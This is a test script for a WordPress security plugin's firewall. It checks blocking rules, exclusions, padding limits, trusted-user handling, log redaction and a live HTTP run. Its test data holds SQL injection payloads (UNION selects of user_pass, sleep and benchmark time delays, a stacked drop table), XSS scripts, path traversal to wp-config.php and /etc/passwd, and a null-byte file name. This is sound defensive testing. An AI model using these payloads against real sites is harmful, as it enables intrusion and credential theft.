$ok( 'anomaly-001' === $pfw_v['rule'] && 'block' === $pfw_v['action'] && 'json:list' === $pfw_v['field'], 'firewall finding 2: a request past ' . Perdita_Firewall_Rules::LEAF_CAP . ' values blocks as anomaly-001' );
$ok( 'monitor' === $pfw_run( array( 'config' => $pfw_monitor, 'server' => $pfw_jsrv, 'body' => wp_json_encode( array( 'list' => $pfw_many ) ) ) )['action'], 'firewall finding 2: monitor mode logs anomaly-001 and lets it through' );
$pfw_form = array();
for ( $pfw_i = 0; $pfw_i < 900; $pfw_i++ ) {
	$pfw_form[ 'attribute_' . $pfw_i ] = array( 'name' => 'Size ' . $pfw_i, 'values' => array( 'Small', 'Medium', 'Large' ) );
}
$ok( 'allow' === $pfw_run( array( 'server' => array( 'REQUEST_METHOD' => 'POST' ), 'post' => $pfw_form ) )['action'], 'firewall finding 2: a 900-attribute WooCommerce-style form passes' );
$ok( 'anomaly' === Perdita_Firewall_Rules::category_of( 'anomaly-001' ), 'firewall finding 2: anomaly ids map to the anomaly category' );

// Finding 3: time delays with a nested paren or a function argument.
foreach ( array( '1 and sleep((5))', '1 and sleep(pi())', '1 and sleep( (5) )', '1 and benchmark((5000000),md5(1))', '1;select pg_sleep((5))', '1 and sleep(@d)', "1;waitfor delay ('0:0:5')", '1 and benchmark(power(10,7),md5(1))' ) as $pfw_payload ) {
	$pfw_v = $pfw_run( array( 'get' => array( 'id' => $pfw_payload ) ) );
	$ok( 'block' === $pfw_v['action'], 'firewall finding 3: time delay blocks: ' . $pfw_payload . ( $pfw_v['rule'] ? ' (' . $pfw_v['rule'] . ')' : '' ) );
}
foreach ( array( 'I need sleep (lots of it) before the benchmark (see results).', 'Sleep apnea: a benchmark of CPAP machines' ) as $pfw_text ) {
	$ok( 'allow' === $pfw_run( array( 'server' => array( 'REQUEST_METHOD' => 'POST' ), 'post' => array( 'message' => $pfw_text ) ) )['action'], 'firewall finding 3: prose passes: ' . $pfw_text );
}

// Finding 5: built-in exclusions for the search box and the comment field.
$ok( 'allow' === $pfw_run( array( 'uri' => '/', 'get' => array( 's' => 'what is php://filter' ) ) )['action'], 'firewall finding 5: a search for "what is php://filter" passes' );
$ok( 'allow' === $pfw_run( array( 'uri' => '/', 'get' => array( 's' => '../wp-config.php and /etc/passwd' ) ) )['action'], 'firewall finding 5: a search naming ../wp-config.php passes' );
$ok( 'allow' === $pfw_run( array( 'uri' => '/', 'get' => array( 's' => "' OR '1'='1" ) ) )['action'], 'firewall finding 5: a search holding a tautology passes' );
$ok( 'block' === $pfw_run( array( 'uri' => '/', 'get' => array( 's' => '-1 union select user_pass from wp_users x' ) ) )['action'], 'firewall finding 5: a UNION extraction in the search box still blocks' );
$ok( 'block' === $pfw_run( array( 'uri' => '/', 'get' => array( 's' => '1 and sleep(5)' ) ) )['action'], 'firewall finding 5: a time delay in the search box still blocks' );
$ok( 'block' === $pfw_run( array( 'uri' => '/', 'get' => array( 's' => "1'; drop table wp_users--" ) ) )['action'], 'firewall finding 5: a stacked query in the search box still blocks' );
$ok( 'block' === $pfw_run( array( 'uri' => '/', 'get' => array( 's' => '<script>alert(1)</script>' ) ) )['action'], 'firewall finding 5: a script in the search box still blocks' );
$pfw_comment = function ( $text, $uri = '/wp-comments-post.php' ) use ( $pfw_run ) {
	return $pfw_run( array( 'uri' => $uri, 'server' => array( 'REQUEST_METHOD' => 'POST' ), 'post' => array( 'comment' => $text, 'comment_post_ID' => '5' ) ) );
};
$ok( 'allow' === $pfw_comment( "Try ' OR '1'='1 in the login box and you'll see why prepared statements matter." )['action'], 'firewall finding 5: a logged-out comment with \' OR \'1\'=\'1 passes' );
$ok( 'allow' === $pfw_comment( 'Never let a download link take ../wp-config.php or /etc/passwd.' )['action'], 'firewall finding 5: a comment naming ../wp-config.php passes' );
$ok( 'block' === $pfw_comment( "1' and sleep(5)-- x" )['action'] && 'block' === $pfw_comment( '-1 union select user_pass from wp_users x' )['action'], 'firewall finding 5: UNION and time-delay SQL in a comment still block' );
$ok( 'block' === $pfw_comment( "' OR '1'='1", '/contact/' )['action'], 'firewall finding 5: the comment exclusion applies on wp-comments-post.php only' );
$ok( 'block' === $pfw_run( array( 'uri' => '/wp-comments-post.php', 'server' => array( 'REQUEST_METHOD' => 'POST' ), 'post' => array( 'author' => "' OR '1'='1", 'comment' => 'hi there' ) ) )['action'], 'firewall finding 5: other comment form fields keep every rule' );

// Finding 6: exclusions match on a path segment boundary.
$pfw_seg               = $pfw_cfg;
$pfw_seg['exclusions'] = array( array( 'rule' => 'sqli-005', 'path' => '/wp-json/myplugin', 'param' => '' ) );
$pfw_q                 = array( 'q' => "1' OR '1'='1" );
$ok( 'allow' === $pfw_run( array( 'config' => $pfw_seg, 'uri' => '/wp-json/myplugin', 'get' => $pfw_q ) )['action'] && 'allow' === $pfw_run( array( 'config' => $pfw_seg, 'uri' => '/wp-json/myplugin/v1/x', 'get' => $pfw_q ) )['action'], 'firewall finding 6: an exclusion covers its own path and the paths below it' );
$ok( 'block' === $pfw_run( array( 'config' => $pfw_seg, 'uri' => '/wp-json/myplugin-evil/v1/x', 'get' => $pfw_q ) )['action'], 'firewall finding 6: an exclusion on /wp-json/myplugin never covers /wp-json/myplugin-evil' );
$ok( Perdita_Firewall_Rules::path_covers( '/', '/anything' ) && Perdita_Firewall_Rules::path_covers( '', '/anything' ) && Perdita_Firewall_Rules::path_covers( '/a/', '/a/b' ) && ! Perdita_Firewall_Rules::path_covers( '/a/', '/ab' ), 'firewall finding 6: path_covers() handles the root, an empty path, and a trailing slash' );
$ok( '/wp-json/my-plugin' === Perdita_Firewall_Rules::exclusion_path( '/WP-JSON//my-plugin/./?x=1#top' ) && '/' === Perdita_Firewall_Rules::exclusion_path( '/' ) && '/a/b' === Perdita_Firewall_Rules::exclusion_path( 'a/%62/' ), 'firewall finding 6: exclusion_path() normalizes case, slashes, encoding, and the query' );

/* ---------- normalization and engine helpers ---------- */

$ok( "' or 1=1" === Perdita_Firewall_Rules::normalize( '%2527%20OR%201%3D1' ), 'firewall: normalize() catches double URL encoding of a quote' );
$ok( '<script>' === Perdita_Firewall_Rules::normalize( '&lt;SCRIPT&gt;' ) && 'javascript:' === Perdita_Firewall_Rules::normalize( '&#x6A;avascript&#58;' ), 'firewall: normalize() decodes named and numeric entities' );
$ok( 'sqli' === Perdita_Firewall_Rules::category_of( 'sqli-001' ) && 'php_upload' === Perdita_Firewall_Rules::category_of( 'upload-002' ) && 'probes' === Perdita_Firewall_Rules::category_of( 'probe-001' ), 'firewall: rule ids map to their categories' );
$pfw_ids = array();
foreach ( Perdita_Firewall_Rules::rules() as $pfw_cat => $pfw_list ) {
	foreach ( $pfw_list as $pfw_id => $pfw_pattern ) {
		$pfw_ids[] = $pfw_id;
		$ok( false !== @preg_match( '~' . $pfw_pattern . '~s', '' ), 'firewall: rule ' . $pfw_id . ' compiles' ); // phpcs:ignore WordPress.PHP.NoSilencedErrors.Discouraged -- the assertion is the error check.
	}
}
$ok( count( $pfw_ids ) === count( array_unique( $pfw_ids ) ), 'firewall: every rule id is unique' );
// Padding: no request-wide cap, and each field gets its first 64 KB and last 8 KB.
$pfw_post = array( 'REQUEST_METHOD' => 'POST' );
$pfw_big  = $pfw_run( array( 'server' => $pfw_post, 'post' => array( 'a' => str_repeat( 'x ', 150000 ), 'b' => "1' OR '1'='1" ) ) );
$ok( 'sqli-005' === $pfw_big['rule'] && 'post:b' === $pfw_big['field'], 'firewall padding: 300 KB of filler in one field never hides an attack in the next' );
$pfw_many = array();
for ( $pfw_i = 0; $pfw_i < 14; $pfw_i++ ) {
	$pfw_many[ 'pad' . $pfw_i ] = str_repeat( 'lorem ipsum ', 6000 );
}
for ( $pfw_i = 0; $pfw_i < 200; $pfw_i++ ) {
	$pfw_many[ 'small' . $pfw_i ] = str_repeat( 'lorem ipsum ', 600 );
}
$pfw_many['last'] = '<script>alert(1)</script>';
$pfw_v = $pfw_run( array( 'server' => $pfw_post, 'post' => $pfw_many ) );
$ok( 'xss-001' === $pfw_v['rule'] && in_array( 'inspection_budget_reached', $pfw_v['notes'], true ), 'firewall padding: an attack after 2.5 MB of filler fields still blocks, and the verdict notes inspection_budget_reached' );
unset( $pfw_many['last'] );
$pfw_many['late'] = str_repeat( 'lorem ipsum ', 6000 ) . '<script>alert(1)</script>';
$ok( 'xss-001' === $pfw_run( array( 'server' => $pfw_post, 'post' => $pfw_many ) )['rule'], 'firewall padding: past the 1 MB budget, a field still gets its last 4 KB checked' );
$pfw_many['late'] = '<script>alert(1)</script>' . str_repeat( 'lorem ipsum ', 6000 );
$ok( 'xss-001' === $pfw_run( array( 'server' => $pfw_post, 'post' => $pfw_many ) )['rule'], 'firewall padding: past the 1 MB budget, a field still gets its first 4 KB checked' );
$pfw_v = $pfw_run( array( 'server' => $pfw_post, 'post' => array( 'a' => str_repeat( 'lorem ipsum ', 6000 ) ) ) );
$ok( 'allow' === $pfw_v['action'] && ! in_array( 'inspection_budget_reached', $pfw_v['notes'], true ), 'firewall padding: a 72 KB field stays inside the budget' );
$pfw_v = $pfw_run( array( 'server' => $pfw_post, 'post' => array( 'a' => str_repeat( 'x ', 150000 ) . " 1' OR '1'='1" ) ) );
$ok( 'sqli-005' === $pfw_v['rule'] && ! in_array( 'inspection_truncated', $pfw_v['notes'], true ), 'firewall padding: an attack at the end of a 300 KB field blocks, inspected in full inside the budget' );
$pfw_v = $pfw_run( array( 'server' => $pfw_post, 'post' => array( 'a' => "1' OR '1'='1 " . str_repeat( 'x ', 150000 ) ) ) );
$ok( 'sqli-005' === $pfw_v['rule'], 'firewall padding: an attack at the start of a 300 KB field blocks (the first 64 KB)' );
$pfw_v = $pfw_run( array( 'server' => array( 'REQUEST_METHOD' => 'POST', 'CONTENT_TYPE' => 'application/json' ), 'body' => wp_json_encode( array( 'pad' => str_repeat( 'a', 5000000 ), 'content' => "1' or '1'='1" ) ) ) );
$ok( 'anomaly-003' === $pfw_v['rule'] && 'json:pad' === $pfw_v['field'], 'firewall padding: a 5 MB JSON field with bytes the engine never read is an anomaly for an anonymous visitor' );
$pfw_v = $pfw_run( array( 'server' => array( 'REQUEST_METHOD' => 'POST', 'CONTENT_TYPE' => 'application/json' ), 'body' => wp_json_encode( array( 'pad' => str_repeat( 'a', 900000 ), 'content' => "1' or '1'='1" ) ) ) );
$ok( 'sqli-005' === $pfw_v['rule'] && 'json:content' === $pfw_v['field'], 'firewall padding: a JSON body decodes whole, so a field after the filler blocks' );

// anomaly-003: no byte goes uninspected without a verdict.
$pfw_mid  = str_repeat( 'lorem ipsum ', 8500 ) . " 1' OR '1'='1 " . str_repeat( 'lorem ipsum ', 8500 );
$pfw_fill = array();
for ( $pfw_i = 0; $pfw_i < 16; $pfw_i++ ) {
	$pfw_fill[ 'pad' . $pfw_i ] = str_repeat( 'lorem ipsum ', 5462 );
}
$ok( 'sqli-005' === $pfw_run( array( 'server' => $pfw_post, 'post' => array( 'content' => $pfw_mid ) ) )['rule'], 'firewall anomaly-003: an attack in the middle of a 200 KB field blocks, inspected in full' );
$pfw_v = $pfw_run( array( 'server' => $pfw_post, 'post' => $pfw_fill + array( 'content' => $pfw_mid ) ) );
$ok( 'block' === $pfw_v['action'] && 'anomaly-003' === $pfw_v['rule'] && 'post:content' === $pfw_v['field'] && in_array( 'inspection_budget_reached', $pfw_v['notes'], true ), 'firewall anomaly-003: past 1 MB of filler, the middle of a 200 KB field is an anomaly' );
$pfw_huge = array( 'content' => str_repeat( 'lorem ipsum ', 131072 ) );
$ok( 'allow' === $pfw_run( array( 'server' => $pfw_post, 'post' => $pfw_huge, 'cookie' => $pfw_trust ) )['action'], 'firewall anomaly-003: a trusted editor\'s 1.5 MB post saves' );
$pfw_v = $pfw_run( array( 'server' => $pfw_post, 'post' => $pfw_huge, 'cookie' => $pfw_li ) );
$ok( 'anomaly-003' === $pfw_v['rule'] && Perdita_Core_Firewall::should_wait( $pfw_v, true ), 'firewall anomaly-003: a 1.5 MB post on a request with a cookie waits for WordPress' );
$pfw_mcfg         = $pfw_cfg;
$pfw_mcfg['mode'] = 'monitor';
$ok( 'monitor' === $pfw_run( array( 'config' => $pfw_mcfg, 'server' => $pfw_post, 'post' => $pfw_huge ) )['action'], 'firewall anomaly-003: monitor mode only records the anomaly' );
$pfw_xcfg               = $pfw_cfg;
$pfw_xcfg['exclusions'] = array( array( 'rule' => 'anomaly-003', 'path' => '/', 'param' => 'content' ) );
$pfw_v                  = $pfw_run( array( 'config' => $pfw_xcfg, 'server' => $pfw_post, 'post' => $pfw_huge ) );
$ok( 'allow' === $pfw_v['action'] && in_array( 'inspection_truncated', $pfw_v['notes'], true ), 'firewall anomaly-003: an owner exclusion lets the field through and the verdict notes inspection_truncated' );


/* ---------- request values ---------- */

$ok( "a\u{2400}b <script>%27\t\n" === Perdita_Core_Firewall::clean_text( "a\0b <script>%27\t\n" ), 'firewall: clean_text() marks a null byte and keeps tags, percent codes, tabs, and line breaks for the rules' );
$ok( 'a b' === Perdita_Core_Firewall::clean_text( "a\x07b" ) && '' === Perdita_Core_Firewall::clean_text( array( 'x' ) ), 'firewall: clean_text() replaces a control character, and an array becomes an empty string' );
$ok( 1 === preg_match( '//u', Perdita_Core_Firewall::clean_text( "\xC3\x28 union select" ) ), 'firewall: clean_text() returns valid UTF-8 for broken bytes' );
$pfw_cookies_was = $_COOKIE;
$_COOKIE         = array( 'wordpress_sec_x' => 'a', 'wordpress_logged_' . 'in_x' => 'b', 'wp-postpass_x' => 'c', 'shop' => 'd' );
$pfw_req         = Perdita_Core_Firewall::request();
$ok( array( 'shop' ) === array_keys( $pfw_req['cookie'] ) && true === $pfw_req['known'], 'firewall: request() leaves every WordPress cookie unread and notes only that a cookie came' );
$_COOKIE     = array( 7 => "a\0b", 'cart' => array( 'x' => array( "c\x07d" ) ) );
$pfw_get_was = $_GET;
$_GET        = array( 0 => 'n', 'q' => array( 'x' => "1\0<b>" ) );
$pfw_req     = Perdita_Core_Firewall::request();
$_GET        = $pfw_get_was;
$ok( array( 7 => "a\u{2400}b", 'cart' => array( 'x' => array( 'c d' ) ) ) === $pfw_req['cookie'] && array( 0 => 'n', 'q' => array( 'x' => "1\u{2400}<b>" ) ) === $pfw_req['get'], 'firewall: request() cleans nested values and values with a number for a name' );
$pfw_req['cookie'] = array( 'cart' => array( 'x' => "1' UNION SELECT user_pass FROM wp_users-- -" ) );
$ok( 'allow' !== Perdita_Firewall_Rules::run( Perdita_Core_Firewall::config( array_merge( Perdita_Security::defaults(), array( 'firewall' => true, 'firewall_mode' => 'block' ) ) ), $pfw_req )['action'], 'firewall: an attack in a nested cookie is a match' );
$_COOKIE = array();
$ok( false === Perdita_Core_Firewall::request()['known'], 'firewall: a request with no cookie and no Authorization header is unknown' );
$_COOKIE = $pfw_cookies_was;

/* ---------- waiting for init ---------- */

$pfw_req    = array( 'method' => 'POST', 'uri' => '/wp-json/wp/v2/posts/42?api_key=abc123&x=1', 'ua' => $pfw_ua, 'known' => true );
$pfw_editor = $pfw_run(
	array(
		'uri'    => '/wp-json/wp/v2/posts/42',
		'server' => $pfw_jsrv,
		'body'   => wp_json_encode( array( 'content' => '<!-- wp:code --><pre class="wp-block-code"><code>SELECT 1 UNION SELECT user_pass FROM wp_users;</code></pre><!-- /wp:code -->' ) ),
	)
);
$ok( 'block' === $pfw_editor['action'] && Perdita_Core_Firewall::should_wait( $pfw_editor, true ) && ! Perdita_Core_Firewall::should_wait( $pfw_editor, false ), 'firewall: a content match waits for init when WordPress may know the visitor, and blocks at once otherwise' );
$ok( ! Perdita_Core_Firewall::should_wait( array_merge( $pfw_editor, array( 'action' => 'monitor' ) ), true ), 'firewall: monitor mode never waits' );
foreach ( array( 'probes', 'bad_bots', 'xmlrpc', 'ip_blocklist' ) as $pfw_cat ) {
	$ok( ! Perdita_Core_Firewall::should_wait( array_merge( $pfw_editor, array( 'category' => $pfw_cat ) ), true ), 'firewall: a match in ' . $pfw_cat . ' never waits' );
}
$pfw_done = function () {
	remove_action( 'init', array( 'Perdita_Core_Firewall', 'settle' ), PHP_INT_MIN );
	remove_action( 'shutdown', array( 'Perdita_Core_Firewall', 'settle_early_exit' ), PHP_INT_MIN );
};
$pfw_trusts = new ReflectionMethod( 'Perdita_Core_Firewall', 'can_trust' );
if ( PHP_VERSION_ID < 80100 ) {
	$pfw_trusts->setAccessible( true );
}
$pfw_waits = static function () {
	$prop = new ReflectionProperty( 'Perdita_Core_Firewall', 'pending' );
	if ( PHP_VERSION_ID < 80100 ) {
		$prop->setAccessible( true );
	}
	return null !== $prop->getValue();
};
$pfw_level = ob_get_level();
Perdita_Core_Firewall::wait( $pfw_editor, $pfw_req );
$ok( $pfw_waits() && PHP_INT_MIN === has_action( 'init', array( 'Perdita_Core_Firewall', 'settle' ) ) && PHP_INT_MIN === has_action( 'shutdown', array( 'Perdita_Core_Firewall', 'settle_early_exit' ) ), 'firewall: wait() settles first thing on init, or on shutdown when the request ends sooner' );
$pfw_v = Perdita_Core_Firewall::resolve( true );
$ok( 'allow' === $pfw_v['action'] && 'trusted_user' === $pfw_v['reason'] && ! $pfw_waits() && ob_get_level() === $pfw_level, 'firewall: a user with the capability gets through, and the firewall opens no output buffer' );
$pfw_done();
Perdita_Core_Firewall::wait( $pfw_editor, $pfw_req );
$pfw_v = Perdita_Core_Firewall::resolve( false );
$ok( 'block' === $pfw_v['action'] && in_array( 'deferred', $pfw_v['notes'], true ) && ob_get_level() === $pfw_level, 'firewall: anyone else keeps the block' );
$pfw_done();

$pfw_prev_user = get_current_user_id();
$pfw_users     = array();
foreach ( array( 'editor', 'subscriber' ) as $pfw_role ) {
	$pfw_name               = 'pfw_' . $pfw_role . wp_rand( 1000, 9999 );
	$pfw_users[ $pfw_role ] = wp_insert_user( array( 'user_login' => $pfw_name, 'user_pass' => wp_generate_password( 24 ), 'user_email' => $pfw_name . '@example.test', 'role' => $pfw_role ) );
}
add_filter( 'wp_is_application_passwords_available', '__return_true', 99 );
$pfw_auth_was = array_intersect_key( $_SERVER, array( 'PHP_AUTH_USER' => 1, 'PHP_AUTH_PW' => 1 ) );
foreach ( array( 'editor' => true, 'subscriber' => false ) as $pfw_role => $pfw_want ) {
	unset( $_SERVER['PHP_AUTH_USER'], $_SERVER['PHP_AUTH_PW'] );
	wp_set_current_user( $pfw_users[ $pfw_role ] );
	$ok( $pfw_want === $pfw_trusts->invoke( null, 'edit_posts' ), 'firewall: current_user_can() ' . ( $pfw_want ? 'trusts' : 'never trusts' ) . ' a signed-in ' . $pfw_role );
	wp_set_current_user( 0 );
	$ok( false === $pfw_trusts->invoke( null, 'edit_posts' ), 'firewall: a signed-out visitor is never trusted (' . $pfw_role . ' round)' );
	$pfw_made                 = WP_Application_Passwords::create_new_application_password( $pfw_users[ $pfw_role ], array( 'name' => 'pfw' ) );
	$_SERVER['PHP_AUTH_USER'] = get_userdata( $pfw_users[ $pfw_role ] )->user_login;
	$_SERVER['PHP_AUTH_PW']   = $pfw_made[0];
	$ok( $pfw_want === $pfw_trusts->invoke( null, 'edit_posts' ) && 0 === get_current_user_id(), 'firewall: an application password from ' . $pfw_role . ' settles as ' . ( $pfw_want ? 'allow' : 'block' ) . ', and signs nobody in' );
}
$_SERVER['PHP_AUTH_USER'] = get_userdata( $pfw_users['editor'] )->user_login;
$_SERVER['PHP_AUTH_PW']   = 'wrong wrong wrong';
$ok( false === $pfw_trusts->invoke( null, 'edit_posts' ) && ! has_filter( 'application_password_is_api_request', '__return_true' ), 'firewall: an editor\'s name with a wrong password is never trusted' );
unset( $_SERVER['PHP_AUTH_USER'], $_SERVER['PHP_AUTH_PW'] );
$_SERVER = array_merge( $_SERVER, $pfw_auth_was );
remove_filter( 'wp_is_application_passwords_available', '__return_true', 99 );
wp_set_current_user( $pfw_prev_user );
require_once ABSPATH . 'wp-admin/includes/user.php';
foreach ( $pfw_users as $pfw_uid ) {
	wp_delete_user( $pfw_uid );
}

/* ---------- log ---------- */

$pfw_ref    = Perdita_Core_Firewall::log( $pfw_editor, $pfw_req );
$pfw_recent = Perdita_Core_Firewall::recent( 10 );
$ok( 1 === preg_match( '/^[0-9a-f]{12}$/', $pfw_ref ) && $pfw_ref === $pfw_recent[0]['ref'] && $pfw_editor['rule'] === $pfw_recent[0]['rule'] && 'block' === $pfw_recent[0]['action'], 'firewall log: a match goes to the table, and recent() reads the newest entry back' );
$ok( '/wp-json/wp/v2/posts/42?api_key=(withheld)&x=1' === $pfw_recent[0]['uri'], 'firewall log: the entry withholds a secret in the address' );
$pfw_v = $pfw_run( array( 'uri' => '/x', 'get' => array( 'api_token' => "1' OR '1'='1" ) ) );
Perdita_Core_Firewall::log( $pfw_v, $pfw_req );
$ok( 'query:api_token' === $pfw_v['field'] && Perdita_Core_Firewall::WITHHELD === Perdita_Core_Firewall::recent( 1 )[0]['match'], 'firewall log: the entry withholds the value of a field with a secret name' );
$ok( ! preg_match( '/[<>"\'`]/', Perdita_Core_Firewall::log_text( "<b a=\"1\" b='2'>`x`", 100 ) ), 'firewall log: log_text() drops angle brackets and quotes' );
$pfw_old = $GLOBALS['wpdb']->insert( Perdita_Core_Firewall::table(), array( 'created' => time() - 20 * DAY_IN_SECONDS, 'ref' => 'pfwold', 'entry' => '{"ref":"pfwold"}' ) );
$ok( 1 === $pfw_old && ! in_array( 'pfwold', wp_list_pluck( Perdita_Core_Firewall::recent( 50 ), 'ref' ), true ), 'firewall log: recent() leaves out entries older than 14 days' );
for ( $pfw_i = 0; $pfw_i < 50; $pfw_i++ ) {
	Perdita_Core_Firewall::log( $pfw_v, $pfw_req );
}
$ok( '0' === $GLOBALS['wpdb']->get_var( $GLOBALS['wpdb']->prepare( 'SELECT COUNT(*) FROM %i WHERE ref = %s', Perdita_Core_Firewall::table(), 'pfwold' ) ), 'firewall log: every 50th entry prunes the old ones' );
$ok( array( 'rule' => 'sqli-005', 'path' => '/wp-json/my-plugin/v1', 'param' => 'q' ) === Perdita_Core_Firewall::exclusion_for_entry( array( 'rule' => 'sqli-005', 'uri' => '/WP-JSON//My-Plugin/./v1/?q=1', 'field' => 'query:q' ) ), 'firewall log: the Allow button writes the rule id, a normalized path, and the parameter' );
$ok( null === Perdita_Core_Firewall::exclusion_for_entry( array( 'rule' => 'ip-001', 'uri' => '/' ) ), 'firewall log: an add-on\'s rule offers no Allow button' );

/* ---------- admin section ---------- */

$ok( array() === Perdita_Security_Firewall_Admin::sanitize( array( 'firewall' => '1' ) ), 'firewall admin: sanitize() returns nothing when the form had no firewall section' );
$pfw_clean = Perdita_Security_Firewall_Admin::sanitize(
	array(
		'perdita_fw_section' => '1',
		'firewall'           => '1',
		'firewall_mode'      => 'block',
		'fw_rules'           => array( 'sqli' => '1', 'xss' => '1', 'bogus' => '1' ),
		'fw_trust_roles'     => 'read',
		'fw_exclusions_text' => "sqli-005 | /wp-json/my-plugin/ | q\nxss | /Wp-Admin/<x>\nnot a rule!\n",
	)
);
$ok( true === $pfw_clean['firewall'] && 'block' === $pfw_clean['firewall_mode'] && Perdita_Core_Firewall::CATEGORIES === array_keys( $pfw_clean['fw_rules'] ) && false === $pfw_clean['fw_rules']['rfi'] && 'edit_posts' === $pfw_clean['fw_trust_roles'], 'firewall admin: sanitize() keeps the eight categories and falls back to edit_posts' );
$ok(
	array(
		array( 'rule' => 'sqli-005', 'path' => '/wp-json/my-plugin', 'param' => 'q' ),
		array( 'rule' => 'xss', 'path' => '/wp-admin/x', 'param' => '' ),
	) === $pfw_clean['fw_exclusions'],
	'firewall admin: sanitize() parses exclusion lines and drops a bad rule name'
);
ob_start();
Perdita_Security_Firewall_Admin::render_section( array_merge( $pfw_settings, array( 'fw_exclusions' => $pfw_clean['fw_exclusions'] ) ) );
$pfw_html = (string) ob_get_clean();
$ok( false !== strpos( $pfw_html, 'name="perdita_fw_section"' ) && false !== strpos( $pfw_html, 'name="fw_rules[php_upload]"' ) && false !== strpos( $pfw_html, 'sqli-005 | /wp-json/my-plugin | q' ), 'firewall admin: render_section() prints the fields and the exclusions' );
$ok( false !== strpos( $pfw_html, 'action=perdita_firewall_allow' ) && false !== strpos( $pfw_html, '_wpnonce=' ), 'firewall admin: each log row gets a nonced Allow link' );

/* ---------- over HTTP ---------- */

// PHP's own web server, with this WordPress behind it, so the firewall runs
// where it does on a site: on plugins_loaded, before the page.
$pfw_port   = wp_rand( 20000, 40000 );
$pfw_router = $pfw_tmp . 'router.php';
file_put_contents(
	$pfw_router,
	'<?php $_SERVER["HTTP_HOST"] = ' . var_export( (string) wp_parse_url( home_url(), PHP_URL_HOST ), true ) . "; function pre_x() {} "
	. '$GLOBALS["wp_filter"] = array( "pre_option_perdita_security_settings" => array( 10 => array( "x" => array( "function" => function () { return ' . var_export( $pfw_settings, true ) . '; }, "accepted_args" => 1 ) ) ),'
	. ' "option_perdita_core" => array( 10 => array( "x" => array( "function" => function ( $v ) { $v = (array) $v; $v["modules"]["security"] = true; return $v; }, "accepted_args" => 1 ) ) ),'
	. ' "template_redirect" => array( 0 => array( "x" => array( "function" => function () { echo "pfw-page-ok"; exit; }, "accepted_args" => 1 ) ) ) );'
	. '$_SERVER["SCRIPT_NAME"] = $_SERVER["PHP_SELF"] = "/index.php"; require ' . var_export( ABSPATH . 'index.php', true ) . ';'
);
$pfw_proc = proc_open( array( PHP_BINARY, '-S', '127.0.0.1:' . $pfw_port, $pfw_router ), array( 1 => array( 'file', '/dev/null', 'w' ), 2 => array( 'file', '/dev/null', 'w' ) ), $pfw_pipes );
$pfw_get  = function ( $path, $args = array() ) use ( $pfw_port ) {
	$r = wp_remote_request( 'http://127.0.0.1:' . $pfw_port . $path, array_merge( array( 'redirection' => 0, 'timeout' => 15, 'user-agent' => 'Mozilla/5.0 pfw' ), $args ) );
	return is_wp_error( $r ) ? array( 0, $r->get_error_message() ) : array( wp_remote_retrieve_response_code( $r ), wp_remote_retrieve_body( $r ) );
};
for ( $pfw_i = 0; $pfw_i < 50 && 200 !== $pfw_get( '/' )[0]; $pfw_i++ ) {
	usleep( 100000 );
}
$pfw_r = $pfw_get( '/?q=hello' );
$ok( 200 === $pfw_r[0] && 'pfw-page-ok' === $pfw_r[1], 'firewall over HTTP: an ordinary request gets the page (' . $pfw_r[0] . ')' );
foreach (
	array(
		'SQL injection in the query'        => array( '/?id=' . rawurlencode( "1' OR '1'='1" ), array() ),
		'a null byte in the query'          => array( '/?f=image.jpg%00.php', array() ),
		'a script in a form'                => array( '/', array( 'method' => 'POST', 'body' => array( 'm' => '<script>alert(1)</script>' ) ) ),
		'a script in a JSON body'           => array( '/', array( 'method' => 'POST', 'headers' => array( 'Content-Type' => 'application/json' ), 'body' => '{"m":"<script>alert(1)</script>"}' ) ),
		'an attack with a made-up cookie'   => array( '/?id=' . rawurlencode( "1' OR '1'='1" ), array( 'headers' => array( 'Cookie' => 'a=b' ) ) ),
		'an attack in a cookie'             => array( '/', array( 'headers' => array( 'Cookie' => 't=' . rawurlencode( "1' AND SLEEP(5)-- x" ) ) ) ),
		'a scanner user agent'              => array( '/', array( 'user-agent' => 'sqlmap/1.8' ) ),
		'a probe for .env'                  => array( '/.env', array() ),
	) as $pfw_label => $pfw_case
) {
	$pfw_r = $pfw_get( $pfw_case[0], $pfw_case[1] );
	$ok( 403 === $pfw_r[0] && false === strpos( $pfw_r[1], 'pfw-page-ok' ) && false !== strpos( $pfw_r[1], 'We blocked your request' ), 'firewall over HTTP: ' . $pfw_label . ' gets the 403 page (' . $pfw_r[0] . ')' );
}
proc_terminate( $pfw_proc );
proc_close( $pfw_proc );

/* ---------- restore ---------- */

$GLOBALS['wpdb']->query( $GLOBALS['wpdb']->prepare( 'TRUNCATE TABLE %i', Perdita_Core_Firewall::table() ) );
if ( '__pfw_absent__' === $pfw_orig[ Perdita_Core_Firewall::DB_OPTION ] ) {
	Perdita_Core_Firewall::uninstall();
	$ok( null === $GLOBALS['wpdb']->get_var( $GLOBALS['wpdb']->prepare( 'SHOW TABLES LIKE %s', Perdita_Core_Firewall::table() ) ) && false === get_option( Perdita_Core_Firewall::DB_OPTION ), 'firewall uninstall: the log table and its version go away' );
}
foreach ( $pfw_orig as $pfw_name => $pfw_value ) {
	'__pfw_absent__' === $pfw_value ? delete_option( $pfw_name ) : update_option( $pfw_name, $pfw_value );
}
foreach ( (array) glob( $pfw_tmp . '*' ) as $pfw_file ) {
	unlink( $pfw_file );
}
rmdir( $pfw_tmp );
